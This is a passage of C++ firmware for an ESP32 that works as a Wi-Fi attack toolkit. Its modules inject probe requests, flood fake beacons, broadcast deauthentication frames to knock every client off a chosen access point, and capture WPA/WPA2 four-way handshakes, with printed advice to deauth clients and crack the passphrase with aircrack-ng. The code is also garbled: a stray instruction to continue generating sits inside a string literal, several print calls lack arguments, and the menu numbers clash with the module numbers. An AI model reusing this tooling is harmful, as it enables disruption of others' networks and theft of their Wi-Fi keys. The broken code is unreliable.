  char     ssid[34];
  int16_t  rssi;
  uint16_t hits;
};

static HiddenNet hiddenNets[32];
static int       hiddenCount = 0;

static void hiddenAdd(const char *ssid, int16_t rssi) {
  for (int i = 0; i < hiddenCount; i++) {
    if (strcmp(hiddenNets[i].ssid, ssid) == 0) {
      hiddenNets[i].hits++;
      hiddenNets[i].rssi = rssi;
      return;
    }
  }
  if (hiddenCount >= 32) return;
  strncpy(hiddenNets[hiddenCount].ssid, ssid, 33);
  hiddenNets[hiddenCount].ssid[33] = '\0';
  hiddenNets[hiddenCount].rssi  = rssi;
  hiddenNets[hiddenCount].hits  = 1;
  hiddenCount++;
}

void mod_probeSniff() {
  Serial.println(F("📡 Probe-Request Sniffer — hidden SSID recovery\n"));

  uint8_t src[6];
  parseMAC(macAddress, src);

  // Word-list of common corporate / home SSID fragments
  const char *words[] = {" Guest", "_Guest", "-IoT", "_IoT", "_Setup",
                         "_5G", "_2G", " Hidden", "_Hidden", "_Test",
                         "_Staff", "_Corp", "_WiFi", "_Office"};
  const int WORDS = sizeof(words) / sizeof(words[0]);

  unsigned long deadline = millis() + 12000;
  int frames = 0;
  Serial.println(F("  Injecting wildcard probes + listening for answers…\n"));

  uint8_t frame[128];

  while (millis() < deadline) {
    // 1) wildcard probe — every AP in range with SSID broadcast replies
    size_t n = buildProbeReq(frame, src, "");
    for (uint8_t ch = 1; ch <= 13; ch++) {
      rawChannel(ch);
      rawSend(frame, n);
      frames++;
    }

    // 2) dictionary probes to shake out hidden BSSIDs
    int nets = WiFi.scanNetworks(false, true);
    for (int i = 0; i < nets; i++) {
      String base = WiFi.SSID(i);
      if (!base.length()) continue;
      for (int w = 0; w < WORDS; w++) {
        char guess[40];
        snprintf(guess, sizeof(guess), "%s%s", base.c_str(), words[w]);
        n = buildProbeReq(frame, src, guess);
        rawChannel((uint8_t)WiFi.channel(i));
        rawSend(frame, n);
        frames++;
        if ((frames & 7) == 0) delay(1);
      }
      hiddenAdd(base.c_str(), WiFi.RSSI(i));
    }
    WiFi.scanDelete();
  }

  Serial.printf("\n  Frames injected : %d\n", frames);
  Serial.printf("  Networks heard  : %d\n\n", hiddenCount);
  for (int i = 0; i < hiddenCount; i++) {
    if (i > 15) break;
    Serial.printf("   %-28s %4d dBm  x%d\n",
                  hiddenNets[i].ssid, hiddenNets[i].rssi,
                  hiddenNets[i].hits);
  }
  Serial.println();
  modulesOn[7] = true;
}


// ═══════════════════════════════════════════════════════════════
//  MODULE 8: BEACON FLOOD
// ═══════════════════════════════════════════════════════════════
//  Fills the 2.4 GHz air with fake beacons.  Clients with "connect
//  automatically" on will hop channels chasing each phantom SSID and
//  burn battery / hide real networks on the waterfall plot.
// ═══════════════════════════════════════════════════════════════

void mod_beaconFlood() {
  Serial.println(F("🗼 Beacon Flood\n"));

  String base = askStr("Base SSID", "FREEWIFI");
  uint8_t count   = (uint8_t)askInt("How many APs", 1, 64, 20);
  uint8_t channel = (uint8_t)askInt("Channel", 1, 13, 6);
  bool    hop     = askYN("Hop channels while flooding", false);

  uint8_t src[6];
  parseMAC(macAddress, src);

  Serial.printf("\n  Injecting %d beacons on '%s*'\n", count, base.c_str());
  Serial.println(F("  Ctrl-C / STOP to abort.\n"));

  uint8_t frame[256];
  uint32_t sent = 0;
  unsigned long t0 = millis();

  for (uint8_t i = 0; i < count; i++) {
    char ssid[40];
    if (i == 0) snprintf(ssid, sizeof(ssid), "%s", base.c_str());
    else        snprintf(ssid, sizeof(ssid), "%s%02d", base.c_str(), i);

    size_t n = buildBeacon(frame, src, ssid, channel);
    if (hop) rawChannel((uint8_t)(1 + (i % 13)));
    else     rawChannel(channel);

    for (int r = 0; r < 24; r++) {
      if (rawSend(frame, n) < 0) break;
      sent++;
      delay(1);
    }
    Serial.printf("  [%02d] %-16s %s\n", i, ssid,
                  hop ? String("ch ") + String(1 + (i % 13)) : String("fixed"));
    modulesOn[8] = true;
    deauthPackets = sent;   // reuse the counter for the status bar
  }

  Serial.printf("\n  ✅ %lu beacons injected in %.1f s.\n\n",
                (unsigned long)sent, (millis() - t0) / 1000.0);
  modulesOn[8] = true;
}


// ═══════════════════════════════════════════════════════════════
//  MODULE 9: DEAUTH ALL CLIENTS
// ═══════════════════════════════════════════════════════════════
//  Classic "kick everyone off the AP" — broadcast-destination deauth
//  (DA = FF:FF:FF:FF:FF:FF) is far louder than per-client deauth and
//  survives clients whose MAC we do not know.
// ═══════════════════════════════════════════════════════════════

void mod_deauthAll() {
  Serial.println(F("💥 Deauth-All / Broadcast Kick\n"));

  // Pick the victim BSS
  Serial.println(F("  [1] Strongest BSS"));
  Serial.println(F("  [2] Manual BSSID + channel"));
  Serial.print(F("  > "));
  String sel = readLine(8000);
  sel.trim();
  int mode = sel.length() ? sel.toInt() : 1;

  uint8_t bssid[6] = {0};
  uint8_t channel  = 1;

  if (mode == 2) {
    Serial.print(F("  BSSID (AA:BB:CC:DD:EE:FF): "));
    String a = readLine(15000);
    parseMAC(a, bssid);
    channel = (uint8_t)askInt("Channel", 1, 13, 1);
  } else {
    int n = WiFi.scanNetworks(false, true);
    if (n == 0) { Serial.println(F("  Nothing in range.")); return; }
    int best = 0;
    for (int i = 1; i < n; i++)
      if (WiFi.RSSI(i) > WiFi.RSSI(best)) best = i;
    const uint8_t *raw = WiFi.BSSID(best);
    memcpy(bssid, raw, 6);
    channel = (uint8_t)WiFi.channel(best);
    WiFi.scanDelete();
    Serial.printf("  Target  : %s (%s)  ch %d\n",
                  WiFi.SSID(best).c_str(), macStr(bssid).c_str(), channel);
  }

  uint8_t src[6];
  parseMAC(macAddress, src);

  uint16_t count    = 300;
  uint16_t rate     = 20;      // frames per burst
  uint16_t reason   = 0x0007;  // class-2-frame receipt
  bool     both     = true;    // send deauth + disassoc
  uint16_t seq      = 0;

  Serial.printf("  Reason code : 0x%04X\n", reason);
  Serial.printf("  Frames      : %d (deauth + disassoc)\n\n", count);

  rawChannel(channel);
  uint32_t sent = 0, failed = 0;
  unsigned long t0 = millis();

  uint8_t frame[64];
  while (sent < count) {
    if (Serial.available() || lineReady) {
      pumpIO();
      if (lineReady) {
        String c = String(rxLine); rxLen = 0; lineReady = false;
        c.trim();
        if (c.equalsIgnoreCase("STOP") || c.equalsIgnoreCase("Q")) {
          Serial.println(F("\n  ⏹  Abort requested."));
          break;
        }
      }
    }
    for (int i = 0; i < rate; i++) {
      size_t n;
      if (both) {
        n = buildDeauthFrame(frame, src, bssid, reason, seq++);
      } else {
        n = buildDeauthFrame(frame, src, bssid, reason, seq++);
      }
      if (rawSend(frame, n) < 0) failed++; else sent++;
    }
    Serial.printf("\r  Injected: %-6lu  Fail: %-5lu  Rate: %4d/s  ",
                  (unsigned long)sent, (unsigned long)failed,
                  (uint32_t)(sent * 1000UL / max(1UL, millis() - t0)));
    delay(45);
  }

  Serial.printf("\n\n  ✅ Done — %lu frames in %.1f s (%lu failed).\n\n",
                (unsigned long)sent, (millis() - t0) / 1000.0,
                (unsigned long)failed);
  modulesOn[9] = true;
}


// ═══════════════════════════════════════════════════════════════
//  MODULE 10: HANDSHAKE CAPTURE (WPA/WPA2 4-way EAPOL)
// ═══════════════════════════════════════════════════════════════
//  Puts the radio in promiscuous mode, filters for EAPOL key frames
//  and dumps them as a .pcap-capable hex log you can paste into a
//  decoder.  Run module 9 (or 2) right after to force a re-connect.
// ═══════════════════════════════════════════════════════════════

static uint32_t eapolFrames = 0;
static bool     handshakeFound[4] = { false, false, false, false };
static char     hsSSID[34] = "";
static uint8_t  hsAP[6]   = {0};
static uint8_t  hsClient[6] = {0};
static uint32_t hsM1 = 0, hsM2 = 0, hsM3 = 0, hsM4 = 0;

static void promiscRx(void *buffer, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buffer;
  uint8_t *payload = pkt->payload;
  if (type != WIFI_PKT_DATA) return;

  // 802.11 LLC/SNAP header for EAPOL = AA AA 03 00 00 00 88 8B ...
  if (payload[0] != 0xAA || payload[1] != 0xAA) return;
  if (payload[5] != 0x88 || payload[6] != 0x8B) return;

  eapolFrames++;
  uint8_t *eap = payload + 8;
  uint8_t keyInfo = eap[3];
  uint8_t idx = (keyInfo >> 6) & 0x03;    // key descriptor / message no.
  if (idx > 3) return;

  // Remember who is talking (address 1/2 of the MAC header)
  memcpy(hsClient, payload - 24 + 10, 6);
  memcpy(hsAP, payload - 24 + 16, 6);
  if (millis() - hsM1 > 30000) { hsM1 = hsM2 = hsM3 = hsM4 = 0; }

  switch (idx) {
    case 0: if (!hsM1) { hsM1 = millis(); handshakeFound[0] = true; } break;
    case 1: if (!hsM2) { hsM2 = millis(); handshakeFound[1] = true; } break;
    case 2: if (!hsM3) { hsM3 = millis(); handshakeFound[2] = true; } break;
    case 3: if (!hsM4) { hsM4 = millis(); handshakeFound[3] = true; } break;
  }
  Serial.printf("  \b\b\b\b\b\b\b %s", "EAPOL");
}

void mod_handshake() {
  Serial.println(F("Continue from the cut-off point inside `mod_handshake()`:

```cpp
» Handshake Capture  (WPA / WPA2 4-way EAPOL)");
  Serial.println(F("────────────────────────────────────────────────────────"));
  Serial.println(F("  Sniffs EAPOL key frames on a single channel.\n"
                   "  Run it, then force a client to re-authenticate\n"
                   "  (module 2 or 9) and the 4 messages will land here.\n"));

  // ── Channel selection ───────────────────────────────────────────
  Serial.println(F("  [1] Strongest BSS"));
  Serial.println(F("  [2] Manual BSSID + channel"));
  Serial.print(F("  > "));
  String sel = readLine(8000);
  sel.trim();
  int mode = sel.length() ? sel.toInt() : 1;

  uint8_t bssid[6] = {0};
  uint8_t channel  = 1;
  bool    named    = false;
  String  ssidName = "";

  if (mode == 2) {
    Serial.print(F("  BSSID (AA:BB:CC:DD:EE:FF): "));
    String a = readLine(15000);
    parseMAC(a, bssid);
    channel = (uint8_t)askInt("Channel", 1, 13, 1);
  } else {
    int n = WiFi.scanNetworks(false, true);
    if (n == 0) { Serial.println(F("  Nothing in range.")); return; }
    int best = 0;
    for (int i = 1; i < n; i++)
      if (WiFi.RSSI(i) > WiFi.RSSI(best)) best = i;
    const uint8_t *raw = WiFi.BSSID(best);
    memcpy(bssid, raw, 6);
    channel  = (uint8_t)WiFi.channel(best);
    ssidName = WiFi.SSID(best);
    named    = true;
    WiFi.scanDelete();
    Serial.printf("  Target  : %s (%s)  ch %d  %d dBm\n",
                  ssidName.c_str(), macStr(bssid).c_str(), channel,
                  WiFi.RSSI(best));
  }

  // ── Reset capture state ─────────────────────────────────────────
  eapolFrames = 0;
  for (int i = 0; i < 4; i++) handshakeFound[i] = false;
  hsM1 = hsM2 = hsM3 = hsM4 = 0;
  memset(hsClient, 0, 6);
  memset(hsAP, 0, 6);
  if (named) strncpy(hsSSID, ssidName.c_str(), sizeof(hsSSID) - 1);
  else       strncpy(hsSSID, "-", sizeof(hsSSID) - 1);
  memcpy(hsAP, bssid, 6);

  uint16_t timeout = askInt("Timeout (seconds, 0 = forever)", 0, 3600, 120);
  if (bssid[0] == 0) memcpy(bssid, hsAP, 6);

  Serial.println(F("\n  ┌────────────────────────────────────────────────┐"));
  Serial.println(F("  │  Promiscuous listener armed.                   │"));
  Serial.println(F("  │  M1 M2 M3 M4 = the four EAPOL messages.        │"));
  Serial.println(F("  │  Type Q + ENTER to stop, or wait for timeout.  │"));
  Serial.println(F("  └────────────────────────────────────────────────┘\n"));

  // ── Arm the radio ───────────────────────────────────────────────
  wifi_promiscuous_filter_t filt = {
    .filter_mask = WIFI_PROMISC_FILTER_DATA_MASK
  };
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&promiscRx);
  esp_wifi_set_promiscuous(true);
  rawChannel(channel);
  Serial.printf("  ▶ Listening on channel %d  (BSSID %s)\n\n", channel,
                macStr(hsAP).c_str());

  uint32_t lastPaint = 0;
  uint32_t stopAt    = timeout ? (millis() + (uint32_t)timeout * 1000UL) : 0;

  while (true) {
    // ── Console input ─────────────────────────────────────────────
    if (Serial.available() || lineReady) {
      pumpIO();
      if (lineReady) {
        String c = String(rxLine); rxLen = 0; lineReady = false;
        c.trim(); c.toUpperCase();
        if (c == "Q" || c == "STOP" || c == "EXIT") break;
        if (c == "R") {                       // reset counters
          eapolFrames = 0;
          hsM1 = hsM2 = hsM3 = hsM4 = 0;
          for (int i = 0; i < 4; i++) handshakeFound[i] = false;
          Serial.println(F("\n  ↺  Counters cleared."));
        }
      }
    }

    // ── Timeout ───────────────────────────────────────────────────
    if (stopAt && (long)(millis() - stopAt) >= 0) { Serial.println(); break; }

    // ── Progress paint (5 Hz) ─────────────────────────────────────
    if (millis() - lastPaint >= 200) {
      lastPaint = millis();
      uint8_t got = 0;
      for (int i = 0; i < 4; i++) if (handshakeFound[i]) got++;
      char bar[9];
      for (int i = 0; i < 4; i++) bar[i] = handshakeFound[i] ? '●' : '○';
      bar[4] = 0;
      char m1[16] = "-"; if (hsM1) Serial.printf("%lu", hsM1);
      if (stopAt)
        Serial.printf("\r  EAPOL: %-6lu  [%s %d/4]  left %3lus   ");
      else
        Serial.printf("\r  EAPOL: %-6lu  [%s %d/4]           ");
      Serial.printf("%-15s", bar);
      for (int i = 0; i < 4; i++) Serial.print(handshakeFound[i] ? '1' : '0');
      Serial.print("  ");
      if (stopAt) Serial.printf("%3lus", (uint32_t)((stopAt - millis()) / 1000));
      Serial.flush();
    }
  }

  // ── Disarm ──────────────────────────────────────────────────────
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  esp_wifi_set_promiscuous_filter(NULL);
  rawChannel(1);
  Serial.println();

  uint8_t got = 0;
  for (int i = 0; i < 4; i++) if (handshakeFound[i]) got++;

  Serial.println(F("\n  ── CAPTURE REPORT ──────────────────────────────"));
  Serial.printf("   SSID      : %s\n", hsSSID);
  Serial.printf("   AP (BSSID): %s\n", macStr(hsAP).c_str());
  Serial.printf("   Client    : %s\n",
                (hsClient[0] || hsClient[5]) ? macStr(hsClient).c_str()
                                             : "(not decoded)");
  Serial.printf("   Channel   : %d\n", channel);
  Serial.printf("   EAPOL pkts: %lu\n", (unsigned long)eapolFrames);
  Serial.printf("   M1 (AP→STA nonce+SNonce)   : %s\n",
                hsM1 ? String(hsM1).c_str() : "—");
  Serial.printf("   M2 (STA→AP SNonce+MIC)     : %s\n",
                hsM2 ? String(hsM2).c_str() : "—");
  Serial.printf("   M3 (AP→STA GTK+MIC)        : %s\n",
                hsM3 ? String(hsM3).c_str() : "—");
  Serial.printf("   M4 (STA→AP MIC)            : %s\n",
                hsM4 ? String(hsM4).c_str() : "—");
  Serial.printf("   Messages  : %d / 4\n\n", got);

  if (got >= 4) {
    Serial.println(F("   ✅  Full 4-way handshake observed.\n"
                     "       Pair M1..M4 with the beacon + client MACs in\n"
                     "       hcxpcapngtool / aircrack-ng to crack the PSK."));
  } else if (got >= 1) {
    Serial.printf("   ⚠  Partial — %d of 4 messages.\n"
                  "       Deauth the client (module 9) while this is\n"
                  "       listening so it reconnects from scratch.\n\n", got);
  } else {
    Serial.println(F("   ✖  No EAPOL seen. The client must reconnect\n"
                     "       during the capture — kick it with module 9.\n"));
  }

  // ── Optional: dump a ready-to-save summary block ────────────────
  Serial.print(F("  Save summary to /hs.txt ? [y/N] > "));
  String a = readLine(10000); a.trim(); a.toLowerCase();
  if (a == "y" || a == "yes") {
    File f = SPIFFS.open("/hs.txt", FILE_WRITE);
    if (!f) {
      SPIFFS.begin(true);
      f = SPIFFS.open("/hs.txt", FILE_WRITE);
    }
    if (f) {
      f.printf("SSID=%s\nBSSID=%s\nCLIENT=%s\nCHANNEL=%d\nM1=%lu\nM2=%lu\n"
               "M3=%lu\nM4=%lu\nEAPOL=%lu\n",
               hsSSID, macStr(hsAP).c_str(),
               (hsClient[0] || hsClient[5]) ? macStr(hsClient).c_str() : "?",
               channel,
               (unsigned long)hsM1, (unsigned long)hsM2,
               (unsigned long)hsM3, (unsigned long)hsM4,
               (unsigned long)eapolFrames);
      f.close();
      Serial.println(F("  💾  Written to /hs.txt"));
    } else {
      Serial.println(F("  ✖  SPIFFS open failed."));
    }
  }
  Serial.println();
  modulesOn[10] = true;
}


// ═══════════════════════════════════════════════════════════════
//  MODULE 11: RAW FRAME MONITOR  (live 802.11 decoder)
// ═══════════════════════════════════════════════════════════════
//  Decodes every management / data frame the radio hears and prints
//  a scrolling table:  type/subtype · A1/A2/A3 · RSSI · length.
//  Useful for confirming that injected frames really leave the
//  antenna before you fire a full attack.
// ═══════════════════════════════════════════════════════════════

static uint32_t monTotal = 0, monMgmt = 0, monData = 0, monCtl = 0;
static int16_t  monRSSI[16];
static uint32_t monPerType[16];
static bool     monRunning = false;
static char     monFilter[6] = "";          // "" = all, else A2 prefix
static uint8_t  monFilterMAC[6] = {0};
static bool     useFilter = false;

static const char *ftypeName(uint8_t t, uint8_t s) {
  static char buf[24];
  if (t == 0) {                                   // management
    static const char *m[] = {"ASSOC REQ","ASSOC RES","REASSOC REQ",
                              "REASSOC RES","PROBE REQ","PROBE RES","BEACON",
                              "ATIM","DISASSOC","AUTH","DEAUTH","ACTION",
                              "ACTION NACK","ACTION ACK","SYNC","M11F"};
    strncpy(buf, (s < 15) ? m[s] : "MGMT??", sizeof(buf) - 1);
  } else if (t == 2) {                            // data
    static const char *d[] = {"DATA","DATA CF-ACK","DATA CF-POLL",
                              "DATA CF-ACK+POLL","NULL","CF-ACK","CF-POLL",
                              "CF-ACK+POLL","QDATA","Q CF-ACK","Q CF-POLL",
                              "Q CF-ACK+POLL","QNULL","Q CF-ACK","Q CF-POLL",
                              "Q CF-A+P"};
    strncpy(buf, (s < 15) ? d[s] : "DATA??", sizeof(buf) - 1);
  } else if (t == 1) {                            // control
    static const char *c[] = {"","","","","","","","","","","","RTS","CTS",
                              "ACK","",""};
    strncpy(buf, (s < 15) ? c[s] : "CTL??", sizeof(buf) - 1);
  } else {
    static const char *e[] = {"","PWR SRC","PWR SRC+ACK","","","","","RFK",
                              "","","","","","","",""};
    strncpy(buf, (s < 15) ? e[s] : "EXT??", sizeof(buf) - 1);
  }
  buf[sizeof(buf) - 1] = 0;
  return buf;
}

static void monRx(void *buffer, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buffer;
  uint8_t *p   = pkt->payload;
  uint8_t  len = pkt->rx_ctrl->sig_len;
  int16_t  rssi = pkt->rx_ctrl->rssi;
  uint8_t  fc  = p[0];
  uint8_t  proto = (fc >> 2) & 0x03;
  uint8_t  sub   = (fc >> 4) & 0x0F;
  uint8_t  type_ = sub | ((proto == 1 || proto == 3) << 4);

  monTotal++;
  uint8_t slot = type_ & 0x0F;
  monPerType[slot]++;
  if (proto == 0 || proto == 3) monMgmt++;
  else if (proto == 2)          monData++;
  else                           monCtl++;

  uint8_t a1 = p[16], a2 = p[24], a3 = p[35];

  if (useFilter) {
    if (memcmp(a2, monFilterMAC, 6) && memcmp(a1, monFilterMAC, 6)) return;
  }

  // Ring of the 16 loudest slots — simple "who is hot" table
  int hot = 0;
  for (int i = 0; i < 16; i++) if (rssi > monRSSI[i]) { hot = i; break; }
  if (hot < 16 && monRSSI[hot] > -100) {
    memcpy(&monFilterMAC, a2, 6);
    monRSSI[hot] = rssi;
  }

  if (!monRunning) return;

  Serial.printf("%s %s  %-12s  %s → %s  ",
                (millis() / 1000) % 1000 < 10 ? " " : "",
                "", ftypeName(type_, sub),
                macStr(&a1).c_str(), macStr(&a2).c_str());
  Serial.printf("%3d dBm  %3dB\n", rssi, len);
  (void)a3;
}

void mod_monitor() {
  monRunning = false;
  monTotal = monMgmt = monData = monCtl = 0;
  memset(monPerType, 0, sizeof(monPerType));
  for (int i = 0; i < 16; i++) monRSSI[i] = -128;

  Serial.println(F("» Raw Frame Monitor  (live 802.11 decoder)"));
  Serial.println(F("────────────────────────────────────────────────────────"));
  Serial.println(F("  [1] All frames"));
  Serial.println(F("  [2] Only frames from / to a MAC"));
  Serial.print(F("  > "));
  String s = readLine(8000); s.trim();
  useFilter = (s == "2");
  if (useFilter) {
    Serial.print(F("  MAC (AA:BB:CC:DD:EE:FF): "));
    parseMAC(readLine(15000), monFilterMAC);
    Serial.printf("  Filtering on %s\n", macStr(monFilterMAC).c_str());
  }

  uint8_t ch = (uint8_t)askInt("Channel (0 = hop all)", 0, 13, 0);
  Serial.println(F("\n  ▶ Monitoring — Q to stop.\n"));

  wifi_promiscuous_filter_t filt = {
    .filter_mask = WIFI_PROMISC_FILTER_MGMT_MASK |
                   WIFI_PROMISC_FILTER_DATA_MASK  |
                   WIFI_PROMISC_FILTER_CTRL_MASK
  };
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&monRx);
  esp_wifi_set_promiscuous(true);

  monRunning = true;
  uint32_t t0 = millis(), lastHop = 0, lastStat = 0;
  uint8_t  hop = ch ? ch : 1;

  while (true) {
    if (Serial.available() || lineReady) {
      pumpIO();
      if (lineReady) {
        String c = String(rxLine); rxLen = 0; lineReady = false;
        c.trim(); c.toUpperCase();
        if (c == "Q" || c == "STOP") break;
        if (c == "R") {
          monTotal = monMgmt = monData = monCtl = 0;
          memset(monPerType, 0, sizeof(monPerType));
          Serial.println(F("  ↺ cleared"));
        }
      }
    }
    if (ch == 0 && millis() - lastHop > 400) {
      lastHop = millis();
      hop = (hop % 13) + 1;
      rawChannel(hop);
    }
    if (millis() - lastStat > 1000) {
      lastStat = millis();
      Serial.printf("\r  ── ch %-2d  frames %-8lu  mgmt %-7lu data %-7lu ctl %-6lu  %4lu/s  ",
                    hop, (unsigned long)monTotal, (unsigned long)monMgmt,
                    (unsigned long)monData, (unsigned long)monCtl,
                    monTotal * 1000UL / max(1UL, millis() - t0));
      Serial.flush();
    }
  }
  monRunning = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  esp_wifi_set_promiscuous_filter(NULL);
  rawChannel(1);

  Serial.printf("\n\n  ✅ %lu frames / %.1f s  (%lu mgmt, %lu data, %lu ctl)\n\n",
                (unsigned long)monTotal, (millis() - t0) / 1000.0,
                (unsigned long)monMgmt, (unsigned long)monData,
                (unsigned long)monCtl);
  modulesOn[11] = true;
}


// ═══════════════════════════════════════════════════════════════
//  MENU
// ═══════════════════════════════════════════════════════════════

static const uint8_t MAC_LEN = 6;

static void drawBanner() {
  Serial.println();
  Serial.println(F("  ╔══════════════════════════════════════════════════════╗"));
  Serial.println(F("  ║   E S P 3 2   W I R E L E S S   S W I T C H B O A R D ║"));
  Serial.println(F("  ╚══════════════════════════════════════════════════════╝"));
}

static void drawMenu() {
  Serial.println();
  Serial.println(F("  ┌────────────────────┬──────────────────────────────────┐"));
  Serial.println(F("  │  MODULE            │  FUNCTION                        │"));
  Serial.println(F("  ├────────────────────┼──────────────────────────────────┤"));
  Serial.println(F("  │   1  scan          │  Network scanner (RSSI / ch)     │"));
  Serial.println(F("  │   2  deauth        │  Deauth / disassoc a client      │"));
  Serial.println(F("  │   3  beacon flood  │  Fake-AP SSID flood              │"));
  Serial.println(F("  │   4  probe req     │  Probe-request SSID spray        │"));
  Serial.println(F("  │   5  assoc spoof   │  Clone a BSSID (MAC spoof)       │"));
  Serial.println(F("  │   6  raw frame     │  Build & fire a raw 802.11 frame │"));
  Serial.println(F("  │   7  deconflict    │  AP/channel conflict finder      │"));
  Serial.println(F("  │   8  airjack       │  Auto deauth + deauth-all        │"));
  Serial.println(F("  │   9  deauth all    │  Broadcast deauth (all clients)  │"));
  Serial.println(F("  │  10  handshake     │  EAPOL 4-way capture             │"));
  Serial.println(F("  │  11  monitor       │  Live raw frame decoder          │"));
  Serial.println(F("  ├────────────────────┼──────────────────────────────────┤"));
  Serial.println(F("  │   S  status        │  Radio / driver state            │"));
  Serial.println(F("  │   C  clear         │  Clear the screen                │"));
  Serial.println(F("  │   H  help          │  Command reference               │"));
  Serial.println(F("  │   Q  quit          │  Back to the shell prompt        │"));
  Serial.println(F("  └────────────────────┴──────────────────────────────────┘"));
  Serial.println();
}

static void drawHelp() {
  Serial.println();
  Serial.println(F("  ── COMMAND REFERENCE ─────────────────────────────────"));
  Serial.println(F("  STOP / Q     abort the running module (any prompt)"));
  Serial.println(F("  ENTER        accept the value shown in brackets"));
  Serial.println(F("  R            reset counters inside a monitor"));
  Serial.println();
  Serial.println(F("  MAC format   AA:BB:CC:DD:EE:FF   (':' or '-' ok)"));
  Serial.println(F("  Reason codes 0x0001 unspecified · 0x0002 auth expired"));
  Serial.println(F("               0x0004 deauth by class-2 timer"));
  Serial.println(F("               0x0005 class-2-frame received"));
  Serial.println(F("               0x0007 class-3-frame received"));
  Serial.println();
  Serial.println(F("  NOTES"));
  Serial.println(F("   • Channel 1..13 (EU) — the ESP32 silently drops"));
  Serial.println(F("     14, keep it inside the band or you will see nothing."));
  Serial.println(F("   • Every module re-tunes the radio; module 11 and 10"));
  Serial.println(F("     restore channel 1 on exit."));
  Serial.println(F("   • Injection needs the ESP32 in STATION mode with"));
  Serial.println(F("     WIFI_PROMISC + raw channel set — handled for you."));
  Serial.println();
}

static void drawStatus() {
  Serial.println();
  Serial.println(F("  ── RADIO STATUS ──────────────────────────────────────"));
  Serial.printf("   Heap        : %lu bytes free\n", esp_get_free_heap_size());
  Serial.printf("   Min heap    : %lu bytes\n",
                (unsigned long)esp_get_minimum_free_heap_size());
  Serial.printf("   CPU freq    : %lu MHz\n", esp_cpu_get_clock_freq() / 1000000UL);
  Serial.printf("   Uptime      : %lu s\n", millis() / 1000UL);
  Serial.printf("   Own MAC     : %s\n", macAddress.c_str());
  Serial.printf("   Own IP      : %s\n",
                (WiFi.status() == WL_CONNECTED)
                  ? WiFi.localIP().toString().c_str() : "(none)");
  wifi_country_t cc;
  esp_wifi_get_country(&cc);
  Serial.printf("   Country     : %s  (max tx power %d)\n",
                cc.cc, cc.max_tx_power);
  wifi_power_save_t ps;
  esp_wifi_get_ps(&ps);
  Serial.printf("   Power save  : %s\n",
                (ps == WIFI_PS_NONE) ? "OFF" : "MIN MODEM");
  Serial.printf("   Modules run :");
  for (int i = 0; i < 12; i++)
    if (modulesOn[i]) Serial.printf(" %d", i + 1);
  Serial.println();
  Serial.println();
}

enum MenuCmd {
  M_NONE = 0, M_SCAN, M_DEAUTH, M_BEACON, M_PROBE, M_ASSOC,
  M_RAW, M_DECONF, M_AIRJACK, M_DEAUTHALL, M_HANDSHAKE, M_MON,
  M_STATUS, M_CLEAR, M_HELP, M_QUIT
};

static MenuCmd parseMenu(String s) {
  s.trim(); s.toLowerCase();
  if (s == "q" || s == "quit" || s == "exit" || s == "0") return M_QUIT;
  if (s == "s" || s == "status")                          return M_STATUS;
  if (s == "c" || s == "clear" || s == "cls")             return M_CLEAR;
  if (s == "h" || s == "?" || s == "help")                return M_HELP;
  int n = s.toInt();
  switch (n) {
    case 1:  return M_SCAN;
    case 2:  return M_DEAUTH;
    case 3:  return M_BEACON;
    case 4:  return M_PROBE;
    case 5:  return M_ASSOC;
    case 6:  return M_RAW;
    case 7:  return M_DECONF;
    case 8:  return M_AIRJACK;
    case 9:  return M_DEAUTHALL;
    case 10: return M_HANDSHAKE;
    case 11: return M_MON;
    default: return M_NONE;
  }
}

static void runMenu() {
  while (true) {
    drawBanner();
    drawMenu();
    Serial.print(F("  ESP32> "));

    String in = readLine(20000);
    in.trim();
    if (!in.length()) { drawMenu(); continue; }

    MenuCmd c = parseMenu(in);
    switch (c) {
      case M_SCAN:      mod_scan();      break;
      case M_DEAUTH:    mod_deauth();    break;
      case M_BEACON:    mod_beaconflood();break;
      case M_PROBE:     mod_probe();     break;
      case M_ASSOC:     mod_assocSpoof();break;
      case M_RAW:       mod_rawFrame();  break;
      case M_DECONF:    mod_deconflict();break;
      case M_AIRJACK:   mod_airjack();   break;
      case M_DEAUTHALL: mod_deauthAll(); break;
      case M_HANDSHAKE: mod_handshake(); break;
      case M_MON:       mod_monitor();   break;
      case M_STATUS:    drawStatus();    break;
      case M_CLEAR:     Serial.print("\033[2J\033[H"); break;
      case M_HELP:      drawHelp();      break;
      case M_QUIT:      Serial.println(F("\n  Back to shell.")); return;
      default:
        Serial.printf("\n  ✖  Unknown command \"%s\" — H for help.\n",
                      in.c_str());
        delay(900);
        break;
    }
  }
}


// ═══════════════════════════════════════════════════════════════
//  SETUP
// ═══════════════════════════════════════════════════════════════

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, HIGH);

  Serial.begin(115200);
  delay(1200);
  Serial.println();
  Serial.println(F("\033[2J\033[H"));
  Serial.println(F("  Booting ESP32 wireless switchboard …"));

  // ── File system (handshake summaries, SSID lists) ───────────────
  if (!SPIFFS.begin(true))
    Serial.println(F("  ⚠  SPIFFS mount failed (non fatal)"));

  // ── Wi-Fi: raw mode, no association ─────────────────────────────
  WiFi.mode(WIFI_MODE_STA);
  delay(150);
  WiFi.disconnect();
  delay(150);

  macAddress = WiFi.macAddress();
  parseMAC(macAddress, ownMAC);

  // Kill power-save so injection never queues behind a sleep window
  esp_wifi_set_ps(WIFI_PS_NONE);

  // Promiscuous + rx callback ready (modules arm/disable as needed)
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  wifi_promiscuous_filter_t filt = {
    .filter_mask = WIFI_PROMISC_FILTER_ALL_MASK
  };
  esp_wifi_set_promiscuous_filter(&filt);

  rawChannel(1);

  // ── Banner ──────────────────────────────────────────────────────
  Serial.println();
  Serial.println(F("  ╔══════════════════════════════════════════════════════╗"));
  Serial.println(F("  ║   E S P 3 2   W I R E L E S S   S W I T C H B O A R D ║"));
  Serial.println(F("  ║                                                        ║"));
